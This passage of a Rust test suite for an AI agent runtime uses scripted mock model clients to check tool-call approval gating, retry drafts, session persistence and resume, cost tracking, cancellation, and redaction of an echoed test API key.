    let client = CapturingClient {
        scripts: Mutex::new(vec![
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta(
                        "call_1",
                        MockEchoTool::NAME,
                        r#"{"message":"completed"}"#,
                    ),
                },
                AgentEvent::finish("tool_calls"),
            ],
            ok_turn(),
        ]),
        requests: Arc::clone(&requests),
    };
    let config = AgentConfig {
        model: DEEPSEEK_FLASH.into(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(client, ToolRegistry::with_mock_tools(), config)
        .with_image_workspace(workspace);
    let mut rx = runtime
        .submit_user(UserTurn::with_images("look and run the tool", vec![path]))
        .await;
    let events = drain(&mut rx).await;
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. }))
    );

    let image = runtime
        .session_messages()
        .await
        .iter()
        .find_map(|message| {
            message
                .content
                .images()
                .find_map(|image| image.asset().cloned())
        })
        .unwrap();
    std::fs::remove_file(image.path()).unwrap();
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert!(events.iter().any(
        |event| matches!(event, RuntimeEvent::ImageRequestPrepared { images, .. }
        if images.iter().any(|image| !image.included))
    ));
    let requests = requests.lock().unwrap();
    assert_eq!(requests.len(), 2);
    assert!(requests[0]["messages"][0]["content"][1]["image_url"]["url"].is_string());
    let messages = requests[1]["messages"].as_array().unwrap();
    assert!(messages.iter().any(|message| {
        message["role"] == "tool"
            && message["content"]
                .as_str()
                .is_some_and(|text| text.contains("completed"))
    }));
    assert!(
        messages[0]["content"]
            .as_str()
            .unwrap()
            .contains("image unavailable")
    );
}

#[tokio::test]
async fn retries_reserve_the_whole_draft_chain_while_submitted_or_queued() {
    let rejection = vec![AgentEvent::Error {
        message: "provider rejected the prompt".into(),
    }];
    let runtime = AgentRuntime::with_config(
        ScriptedClient::new(vec![rejection; 3]),
        ToolRegistry::default(),
        AgentConfig::builtin(),
    );
    drain(&mut runtime.submit_user("original").await).await;
    let id = runtime.unsent_messages().await[0].id.clone();
    let original = UserTurn::new("original").with_retry_drafts([id.clone()]);
    drain(&mut runtime.submit_user(original.clone()).await).await;
    let edit = runtime.unsent_messages().await[0].id.clone();
    assert_ne!(edit, id);
    for reserved in [&id, &edit] {
        assert!(
            runtime
                .unsent_messages_excluding_retries(std::slice::from_ref(reserved))
                .await
                .is_empty()
        );
    }
    let retry = UserTurn::new("edited again").with_retry_drafts([edit]);
    let turn = runtime.begin_turn(retry.clone()).await.unwrap();
    assert!(runtime.unsent_messages().await.is_empty());
    assert!(!runtime.steer(original.clone()).await);
    assert!(matches!(
        runtime.begin_turn(original.clone()).await,
        Err(AgentError::RetryUnavailable)
    ));
    assert_eq!(runtime.live_turn_id().await, Some(turn));

    let events = drain(&mut runtime.drive_turn().await).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::Error {
            kind: RuntimeFailureKind::Submission,
            ..
        })
    ));
    assert!(
        runtime
            .unsent_messages()
            .await
            .iter()
            .any(|entry| entry.id == id)
    );

    runtime.begin_turn("unrelated turn").await.unwrap();
    assert!(runtime.steer(retry.clone()).await);
    assert!(
        !runtime
            .unsent_messages()
            .await
            .iter()
            .any(|entry| entry.id == id)
    );
    assert!(!runtime.steer(original).await);
    drop(runtime.cancel_turn().await);
    let events = drain(&mut runtime.drive_turn().await).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnCancelled { .. })
    ));
    assert!(
        runtime
            .unsent_messages()
            .await
            .iter()
            .any(|entry| entry.id == id)
    );
}

#[tokio::test]
async fn steering_drain_skips_a_retired_draft_and_delivers_other_follow_ups() {
    let runtime = AgentRuntime::with_config(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
        AgentConfig::builtin(),
    );
    let turn_id = runtime.begin_turn("active prompt").await.unwrap();
    let stale_id = "retired-draft".to_owned();
    let stale = UserTurn::new("stale retry").with_retry_drafts([stale_id.clone()]);
    let (content, unsent) = stale.pending_content();
    // Simulate a queued retry whose source has disappeared since admission.
    runtime
        .state
        .lock()
        .await
        .steering
        .push_back(Steered::User {
            prompt: stale,
            content,
            unsent,
        });
    assert!(runtime.steer("ordinary follow-up").await);

    let events = drain(&mut runtime.drive_turn().await).await;
    assert!(events.iter().any(|event| matches!(event,
        RuntimeEvent::UserRetryUnavailable { turn_id: id, draft_ids }
        if id == &turn_id && draft_ids == std::slice::from_ref(&stale_id))));
    let messages = runtime.session_messages().await;
    let user_text: Vec<_> = messages
        .iter()
        .filter(|message| message.role == crate::Role::User)
        .map(|message| message.content.text())
        .collect();
    assert_eq!(user_text, ["active prompt", "ordinary follow-up"]);
}

#[tokio::test]
async fn confirmed_retry_removes_only_its_draft_chain_after_resuming() {
    let dir = tempfile::tempdir().unwrap();
    let workspace = crate::canonicalize(dir.path()).unwrap();
    let reject = vec![AgentEvent::Error {
        message: "provider rejected the prompt".into(),
    }];
    let config = AgentConfig::builtin();
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(vec![reject; 3]),
        ToolRegistry::default(),
        "system",
        &workspace,
        &config,
    )
    .unwrap();
    drain(&mut runtime.submit_user("same text").await).await;
    drain(&mut runtime.submit_user("same text").await).await;
    let drafts = runtime.unsent_messages().await;
    let unrelated = drafts[1].id.clone();
    drain(
        &mut runtime
            .submit_user(UserTurn::new("edited").with_retry_drafts([drafts[0].id.clone()]))
            .await,
    )
    .await;
    let drafts = runtime.unsent_messages().await;
    assert_eq!(
        drafts.len(),
        3,
        "a failed retry preserves the original draft"
    );
    let id = runtime.session_id().await.unwrap();
    runtime.shutdown().await;

    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let saved = store.load(&id).unwrap();
    let runtime = AgentRuntime::from_session_record(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
        saved,
        store.clone(),
        config,
    );
    let retry = UserTurn::new("accepted edit").with_retry_drafts([drafts[0].id.clone()]);
    let events = drain(&mut runtime.submit_user(retry.clone()).await).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    let drafts = runtime.unsent_messages().await;
    assert_eq!(drafts.len(), 1);
    assert_eq!(drafts[0].id, unrelated);
    assert!(matches!(
        runtime.begin_turn(retry).await,
        Err(AgentError::RetryUnavailable)
    ));
    runtime.shutdown().await;

    let saved = store.load(&id).unwrap();
    assert_eq!(
        saved.turns.len(),
        2,
        "remove the metadata of the retired draft-only turns"
    );
    let rounds = store
        .restore_rounds(&id, &CancellationToken::new())
        .unwrap();
    assert_eq!(rounds.len(), 1);
    assert_eq!(rounds[0].prompt.as_deref(), Some("accepted edit"));
}

#[tokio::test]
async fn persisted_errors_redact_provider_echoes_before_and_after_confirmation() {
    const KEY: &str = "sk-test-echoed-credential";
    for confirmed in [false, true] {
        let workspace = tempfile::tempdir().unwrap();
        let config = AgentConfig {
            api_key: Some(format!(" \t{KEY}\r\n")),
            ..AgentConfig::builtin()
        };
        let mut script = Vec::new();
        if confirmed {
            script.push(AgentEvent::TextDelta {
                text: "partial answer".into(),
            });
        }
        let reported = if confirmed {
            r#"{"error":"provider error for \u0073k-test-echoed-cred\u0065ntial"}"#.to_owned()
        } else {
            format!("provider error for {KEY}")
        };
        let expected = if confirmed {
            r#"{"error":"provider error for [redacted]"}"#
        } else {
            "provider error for [redacted]"
        };
        script.push(AgentEvent::Error { message: reported });
        let runtime = AgentRuntime::with_new_session(
            ScriptedClient::new(vec![script]),
            ToolRegistry::default(),
            "system",
            crate::canonicalize(workspace.path()).unwrap(),
            &config,
        )
        .unwrap();
        let mut rx = runtime.submit_user("question").await;
        let events = drain(&mut rx).await;
        assert!(
            matches!(events.last(), Some(RuntimeEvent::Error { message, .. })
            if message == expected)
        );
        let store = crate::JsonSessionStore::for_workspace(workspace.path()).unwrap();
        let record = store.load(&runtime.session_id().await.unwrap()).unwrap();
        let diagnostic = if confirmed {
            record.turns[0].error.as_deref()
        } else {
            record
                .entries
                .last()
                .unwrap()
                .unsent
                .as_ref()
                .unwrap()
                .error
                .as_deref()
        };
        assert_eq!(diagnostic, Some(expected));
        assert!(!serde_json::to_string(&record).unwrap().contains(KEY));
        let destination = tempfile::tempdir().unwrap();
        let exported = store.export_bundle(&record.id, destination.path()).unwrap();
        let exported = serde_json::to_string(&exported).unwrap();
        assert!(exported.contains("[redacted]"));
        assert!(!exported.contains(KEY));
        runtime.shutdown().await;
    }
}

#[tokio::test]
async fn large_turn_error_is_complete_live_and_bounded_on_disk() {
    let workspace = tempfile::tempdir().unwrap();
    let reported =
        "provider diagnostic 界\n".repeat(crate::session_store::MAX_SAVED_ERROR_BYTES / 8);
    assert!(reported.len() > crate::session_store::MAX_SAVED_ERROR_BYTES);
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(vec![
            vec![
                AgentEvent::TextDelta {
                    text: "partial answer".into(),
                },
                AgentEvent::Error {
                    message: reported.clone(),
                },
            ],
            ok_turn(),
        ]),
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &AgentConfig::builtin(),
    )
    .unwrap();
    let events = drain(&mut runtime.submit_user("question").await).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::Error { kind: RuntimeFailureKind::Execution, message, .. })
        if message == &reported)
    );
    let events = drain(&mut runtime.submit_user("continue").await).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert!(runtime.flush_session().await.is_none());
    let store = crate::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let saved = store.load(&runtime.session_id().await.unwrap()).unwrap();
    let error = saved.turns[0].error.as_deref().unwrap();
    assert!(error.len() <= crate::session_store::MAX_SAVED_ERROR_BYTES);
    assert!(error.starts_with("provider diagnostic"));
    assert!(error.ends_with("[diagnostic shortened for session storage]"));
    assert!(
        Session::from_entries(saved.entries)
            .wire_messages()
            .iter()
            .any(|message| message.content.text() == "partial answer")
    );
    runtime.shutdown().await;
}

#[tokio::test]
async fn persistence_saves_tool_exchange_results() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "thanks".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::with_mock_tools(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    let session_id = runtime.session_id().await.expect("session id");
    let mut rx = runtime.submit_user("please echo").await;
    drain(&mut rx).await;
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    drain(&mut rx).await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(record.turns.len(), 1);
    // Tool outputs persist through the entries' exchanges (single copy).
    let exchange = record
        .entries
        .iter()
        .find_map(|entry| match &entry.kind {
            crate::session_entry::EntryKind::Assistant { exchanges, .. } => exchanges.first(),
            _ => None,
        })
        .expect("assistant entry with an exchange");
    assert_eq!(exchange.call.function.name, MockEchoTool::NAME);
    assert_eq!(
        exchange
            .result
            .as_ref()
            .expect("recorded result")
            .content
            .text(),
        "mock_echo: hi"
    );
}

#[tokio::test]
async fn resumed_runtime_continues_conversation() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::TextDelta {
                text: "hello".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "world".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    let session_id = runtime.session_id().await.expect("session id");
    let mut rx = runtime.submit_user("first").await;
    drain(&mut rx).await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(record.message_count(), 3);

    let resumed = AgentRuntime::from_session_record(
        ScriptedClient::new(vec![vec![
            AgentEvent::TextDelta {
                text: "world".to_string(),
            },
            AgentEvent::finish("stop"),
        ]]),
        ToolRegistry::default(),
        record,
        store,
        AgentConfig::builtin(),
    );
    let mut rx = resumed.submit_user("second").await;
    drain(&mut rx).await;
    let messages = resumed.session_messages().await;
    assert_eq!(messages.len(), 5);
    assert_eq!(messages[3].content.text(), "second");
    assert_eq!(messages[4].content.text(), "world");
}

/// Lifetime session cost must survive resume: it's persisted into the record
/// and restored, so a resumed session's total continues instead of resetting
/// to zero (the bug was `from_session_record` starting from `Default`).
#[tokio::test]
async fn session_cost_persists_across_resume() {
    use crate::model::Usage;

    let workspace = tempfile::tempdir().unwrap();
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(vec![]),
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();
    let session_id = runtime.session_id().await.expect("session id");

    let usage = Usage {
        prompt_tokens: Some(1_000),
        completion_tokens: Some(500),
        total_tokens: Some(1_500),
        reasoning_tokens: None,
        prompt_cache_hit_tokens: Some(400),
        prompt_cache_miss_tokens: Some(600),
    };
    let model = crate::config::AgentConfig::builtin().model;
    runtime.accumulate_request_usage(None, &model, &usage).await;
    let live_cost = runtime.state.lock().await.session_cost;
    runtime.persist().await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert!(
        (record.session_cost.cny - live_cost.cny).abs() < 1e-9
            && (record.session_cost.usd - live_cost.usd).abs() < 1e-9,
        "persisted record must carry the lifetime cost"
    );
    assert_eq!(record.session_cache_hit_tokens, 400);
    assert_eq!(record.session_cache_miss_tokens, 600);

    let resumed = AgentRuntime::from_session_record(
        ScriptedClient::new(vec![]),
        ToolRegistry::default(),
        record,
        store,
        crate::config::AgentConfig::builtin(),
    );
    let restored = resumed.state.lock().await;
    assert!(
        (restored.session_cost.cny - live_cost.cny).abs() < 1e-9,
        "resume must restore the lifetime cost, not reset to zero"
    );
    assert_eq!(restored.session_cache_hit_tokens, 400);
    assert_eq!(restored.session_cache_miss_tokens, 600);
}

#[tokio::test]
async fn unauthorized_api_error_does_not_retry() {
    #[derive(Clone)]
    struct AuthFailClient {
        calls: Arc<Mutex<u32>>,
    }

    #[async_trait::async_trait]
    impl LlmClient for AuthFailClient {
        fn provider_name(&self) -> &'static str {
            "auth-fail"
        }

        fn model(&self) -> &str {
            "auth-fail"
        }

        async fn stream_chat(&self, _request: ChatRequest) -> AgentResult<AgentEventStream> {
            *self.calls.lock().unwrap() += 1;
            Err(AgentError::Api {
                status: reqwest::StatusCode::UNAUTHORIZED,
                message: "invalid key".to_string(),
            })
        }
    }

    let client = AuthFailClient {
        calls: Arc::new(Mutex::new(0)),
    };
    // Pin the language so the localized error assertion is deterministic
    // regardless of the test machine's LANG.
    let config = AgentConfig {
        language: "zh".to_string(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_system_prompt(
        client.clone(),
        ToolRegistry::default(),
        "system",
        config,
        false,
    );

    let mut rx = runtime.submit_user("debug this").await;
    let events = drain(&mut rx).await;

    assert_eq!(*client.calls.lock().unwrap(), 1);
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::Error { message, .. }) if message.contains("401") && message.contains("invalid key")
    ));
}

#[tokio::test]
async fn multi_tool_turn_executes_all_auto_calls_in_order_and_persists() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    0,
                    "call_1",
                    AutoEchoTool::NAME,
                    r#"{"message":"one"}"#,
                ),
            },
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    1,
                    "call_2",
                    AutoEchoTool::NAME,
                    r#"{"message":"two"}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::with_new_session(
        client,
        registry_with_auto_and_mock(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();
    let session_id = runtime.session_id().await.expect("session id");

    let mut rx = runtime.submit_user("run both").await;
    let events = drain(&mut rx).await;

    assert_eq!(started_ids(&events), vec!["call_1", "call_2"]);
    assert_eq!(finished_ids(&events), vec!["call_1", "call_2"]);
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));

    // Persistence announcements are batched: no SessionUpdated may appear
    // between the two ToolCallFinished events of one batch.
    let finished_positions = events
        .iter()
        .enumerate()
        .filter_map(|(index, event)| {
            matches!(event, RuntimeEvent::ToolCallFinished { .. }).then_some(index)
        })
        .collect::<Vec<_>>();
    assert!(
        events[finished_positions[0]..finished_positions[1]]
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::SessionUpdated { .. })),
        "per-call SessionUpdated noise inside a batch"
    );

    let messages = runtime.session_messages().await;
    // system, user, assistant(2 tool_calls), tool(call_1), tool(call_2), assistant("done")
    assert_eq!(messages.len(), 6);
    assert_eq!(messages[2].tool_calls.len(), 2);
    assert_eq!(messages[2].tool_calls[0].id, "call_1");
    assert_eq!(messages[2].tool_calls[1].id, "call_2");
    assert_eq!(messages[3].tool_call_id.as_deref(), Some("call_1"));
    assert_eq!(messages[3].content.text(), "read_file: one");
    assert_eq!(messages[4].tool_call_id.as_deref(), Some("call_2"));
    assert_eq!(messages[4].content.text(), "read_file: two");
    assert_eq!(messages[5].content.text(), "done");

    runtime.shutdown().await;
    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(record.message_count(), 6);
    assert_eq!(record.turns.len(), 1);
}

#[tokio::test]
async fn multi_tool_turn_mixes_auto_and_approval_calls() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    0,
                    "call_1",
                    AutoEchoTool::NAME,
                    r#"{"message":"auto"}"#,
                ),
            },
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    1,
                    "call_2",
                    MockEchoTool::NAME,
                    r#"{"message":"gated"}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry_with_auto_and_mock());

    let mut rx = runtime.submit_user("run both").await;
    let first = drain(&mut rx).await;

    // The auto call completes before the gated call asks for approval.
    assert_eq!(finished_ids(&first), vec!["call_1"]);
    assert!(matches!(
        first.last(),
        Some(RuntimeEvent::ApprovalRequired { tool_call_id: Some(id), .. })
            if id.as_str() == "call_2"
    ));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let second = drain(&mut rx).await;
    assert_eq!(finished_ids(&second), vec!["call_2"]);
    assert!(matches!(
        second.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));

    let messages = runtime.session_messages().await;
    // user, assistant(2 tool_calls), tool(call_1), tool(call_2), assistant("done")
    assert_eq!(messages.len(), 5);
    assert_eq!(messages[1].tool_calls.len(), 2);
    assert_eq!(messages[2].tool_call_id.as_deref(), Some("call_1"));
    assert_eq!(messages[3].tool_call_id.as_deref(), Some("call_2"));
    assert_eq!(messages[3].content.text(), "mock_echo: gated");
}

#[tokio::test]
async fn multi_tool_turn_serializes_two_approvals() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    0,
                    "call_1",
                    MockEchoTool::NAME,
                    r#"{"message":"first"}"#,
                ),
            },
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    1,
                    "call_2",
                    MockEchoTool::NAME,
                    r#"{"message":"second"}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry_with_auto_and_mock());

    let mut rx = runtime.submit_user("run both").await;
    let first = drain(&mut rx).await;
    assert!(finished_ids(&first).is_empty());
    assert!(matches!(
        first.last(),
        Some(RuntimeEvent::ApprovalRequired { tool_call_id: Some(id), .. })
            if id.as_str() == "call_1"
    ));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let second = drain(&mut rx).await;
    assert_eq!(finished_ids(&second), vec!["call_1"]);
    assert!(matches!(
        second.last(),
        Some(RuntimeEvent::ApprovalRequired { tool_call_id: Some(id), .. })
            if id.as_str() == "call_2"
    ));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let third = drain(&mut rx).await;
    assert_eq!(finished_ids(&third), vec!["call_2"]);
    assert!(matches!(
        third.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));

    let messages = runtime.session_messages().await;
    assert_eq!(messages.len(), 5);
    assert_eq!(messages[2].content.text(), "mock_echo: first");
    assert_eq!(messages[3].content.text(), "mock_echo: second");
}

#[tokio::test]
async fn multi_tool_turn_denying_one_call_keeps_batch_running() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    0,
                    "call_1",
                    MockEchoTool::NAME,
                    r#"{"message":"first"}"#,
                ),
            },
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(
                    1,
                    "call_2",
                    MockEchoTool::NAME,
                    r#"{"message":"second"}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry_with_auto_and_mock());

    let mut rx = runtime.submit_user("run both").await;
    drain(&mut rx).await;

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Denied).await;
    let second = drain(&mut rx).await;
    let denied = second
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::ToolCallFinished {
                tool_call_id,
                result,
                ..
            } if tool_call_id.as_str() == "call_1" => Some(result.status),
            _ => None,
        })
        .expect("denied call_1 still records a result");
    assert_eq!(denied, ToolResultStatus::Denied);
    assert!(matches!(
        second.last(),
        Some(RuntimeEvent::ApprovalRequired { tool_call_id: Some(id), .. })
            if id.as_str() == "call_2"
    ));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let third = drain(&mut rx).await;
    assert!(matches!(
        third.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));

    let messages = runtime.session_messages().await;
    // user, assistant(2 tool_calls), tool(denied), tool(success), assistant("done")
    assert_eq!(messages.len(), 5);
    assert!(messages[2].content.text().contains("denied"));
    assert_eq!(messages[3].content.text(), "mock_echo: second");
}

/// First call: yields one text delta then hangs forever; later calls stream
/// normally. Used to exercise mid-stream cancellation and token rotation.
struct HangThenRecoverClient {
    attempts: Arc<Mutex<u32>>,
}

impl HangThenRecoverClient {
    fn new() -> Self {
        Self {
            attempts: Arc::new(Mutex::new(0)),
        }
    }
}

#[async_trait::async_trait]
impl LlmClient for HangThenRecoverClient {
    fn provider_name(&self) -> &'static str {
        "hang-then-recover"
    }

    fn model(&self) -> &str {
        "hang-then-recover"
    }

    async fn stream_chat(&self, _request: ChatRequest) -> AgentResult<AgentEventStream> {
        let attempt = {
            let mut attempts = self.attempts.lock().unwrap();
            *attempts += 1;
            *attempts
        };
        let stream = try_stream! {
            if attempt == 1 {
                yield AgentEvent::TextDelta { text: "partial".to_string() };
                futures_util::future::pending::<()>().await;
            } else {
                yield AgentEvent::TextDelta { text: "recovered".to_string() };
                yield AgentEvent::finish("stop");
            }
        };
        let stream: Pin<Box<dyn Stream<Item = AgentResult<AgentEvent>> + Send>> = Box::pin(stream);
        Ok(stream)
    }
}

#[tokio::test]
async fn cancel_during_stream_keeps_partial_text_and_allows_next_turn() {
    let runtime = AgentRuntime::new(HangThenRecoverClient::new(), ToolRegistry::default());

    let mut rx = runtime.submit_user("hang please").await;
    while let Some(event) = rx.recv().await {
        if matches!(event, RuntimeEvent::AssistantDelta { .. }) {
            break;
        }
    }

    let _ = runtime.cancel_turn().await;

    let mut saw_cancelled = false;
    while let Some(event) = rx.recv().await {
        if matches!(event, RuntimeEvent::TurnCancelled { .. }) {
            saw_cancelled = true;
        }
    }
    assert!(saw_cancelled, "expected TurnCancelled on the live channel");

    let messages = runtime.session_messages().await;
    assert_eq!(messages.len(), 2);
    assert_eq!(messages[1].content.text(), "partial");
    assert!(messages[1].tool_calls.is_empty());

    // Token was rotated: a fresh turn streams to completion.
    let mut rx = runtime.submit_user("again").await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert_eq!(
        runtime
            .session_messages()
            .await
            .last()
            .unwrap()
            .content
            .text(),
        "recovered"
    );
}

#[tokio::test]
async fn cancel_while_waiting_approval_synthesizes_results_for_batch() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: indexed_tool_call_delta(0, "call_1", MockEchoTool::NAME, r#"{"message":"a"}"#),
        },
        AgentEvent::ToolCallDelta {
            delta: indexed_tool_call_delta(1, "call_2", MockEchoTool::NAME, r#"{"message":"b"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("run both").await;
    let first = drain(&mut rx).await;
    assert!(matches!(
        first.last(),
        Some(RuntimeEvent::ApprovalRequired { .. })
    ));

    let mut rx = runtime.cancel_turn().await;
    let events = drain(&mut rx).await;

    assert_eq!(finished_ids(&events), vec!["call_1", "call_2"]);
    assert!(events.iter().all(|event| match event {
        RuntimeEvent::ToolCallFinished { result, .. } => {
            result.status == ToolResultStatus::Error && result.content.text().contains("取消")
        }
        _ => true,
    }));
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnCancelled { .. })
    ));

    // Every tool_call keeps a paired tool message: no dangling calls.
    let messages = runtime.session_messages().await;
    assert_eq!(messages.len(), 4);
    assert_eq!(messages[1].tool_calls.len(), 2);
    assert_eq!(messages[2].tool_call_id.as_deref(), Some("call_1"));
    assert_eq!(messages[3].tool_call_id.as_deref(), Some("call_2"));
}

/// Per-attempt scripted behaviors for stream-robustness tests. Each
/// `stream_chat` call consumes the next behavior and records its settings.
#[derive(Debug, Clone)]
enum AttemptBehavior {
    /// `stream_chat` itself fails with this API status.
    ConnectFail(u16),
    /// Stream errors immediately, before any content.
    StreamErr,
    /// Stream yields text, then errors.
    TextThenErr(String),
    /// Stream yields nothing and pends forever.
    Hang,
    /// Stream yields this text and finishes cleanly.
    Text(String),
}

#[derive(Clone)]
struct AttemptScriptClient {
    inner: Arc<AttemptScriptInner>,
}

struct AttemptScriptInner {
    behaviors: Mutex<Vec<AttemptBehavior>>,
    request_settings: Mutex<Vec<(String, Option<String>)>>,
}

impl AttemptScriptClient {
    fn new(behaviors: Vec<AttemptBehavior>) -> Self {
        Self {
            inner: Arc::new(AttemptScriptInner {
                behaviors: Mutex::new(behaviors),
                request_settings: Mutex::new(Vec::new()),
            }),
        }
    }

    fn request_settings(&self) -> Vec<(String, Option<String>)> {
        self.inner.request_settings.lock().unwrap().clone()
    }

    fn attempts(&self) -> usize {
        self.inner.request_settings.lock().unwrap().len()
    }
}

#[async_trait::async_trait]
impl LlmClient for AttemptScriptClient {
    fn provider_name(&self) -> &'static str {
        "attempt-script"
    }

    fn model(&self) -> &str {
        "attempt-script"
    }

    async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
        self.inner
            .request_settings
            .lock()
            .unwrap()
            .push((request.model, request.reasoning_effort));
        let behavior = {
            let mut behaviors = self.inner.behaviors.lock().unwrap();
            if behaviors.is_empty() {
                AttemptBehavior::Text("default".to_string())
            } else {
                behaviors.remove(0)
            }
        };
        if let AttemptBehavior::ConnectFail(status) = behavior {
            return Err(AgentError::Api {
                status: reqwest::StatusCode::from_u16(status).unwrap(),
                message: "scripted failure".to_string(),
            });
        }
        let stream = try_stream! {
            match behavior {
                AttemptBehavior::ConnectFail(_) => unreachable!("handled above"),
                AttemptBehavior::StreamErr => {
                    Err(AgentError::RequestTimeout { seconds: 1 })?;
                }
                AttemptBehavior::TextThenErr(text) => {
                    yield AgentEvent::TextDelta { text };
                    Err(AgentError::Parse("broken mid-stream".to_string()))?;
                }
                AttemptBehavior::Hang => {
                    futures_util::future::pending::<()>().await;
                }
                AttemptBehavior::Text(text) => {
                    yield AgentEvent::TextDelta { text };
                    yield AgentEvent::finish("stop");
                }
            }
        };
        let stream: Pin<Box<dyn Stream<Item = AgentResult<AgentEvent>> + Send>> = Box::pin(stream);
        Ok(stream)
    }
}

fn turn_finished_telemetry(events: &[RuntimeEvent]) -> Option<super::telemetry::TurnTelemetry> {
    events.iter().find_map(|event| match event {
        RuntimeEvent::TurnFinished { telemetry, .. } => telemetry.clone(),
        _ => None,
    })
}

#[tokio::test(start_paused = true)]
async fn stream_error_before_content_retries_transparently() {
    let client = AttemptScriptClient::new(vec![
        AttemptBehavior::StreamErr,
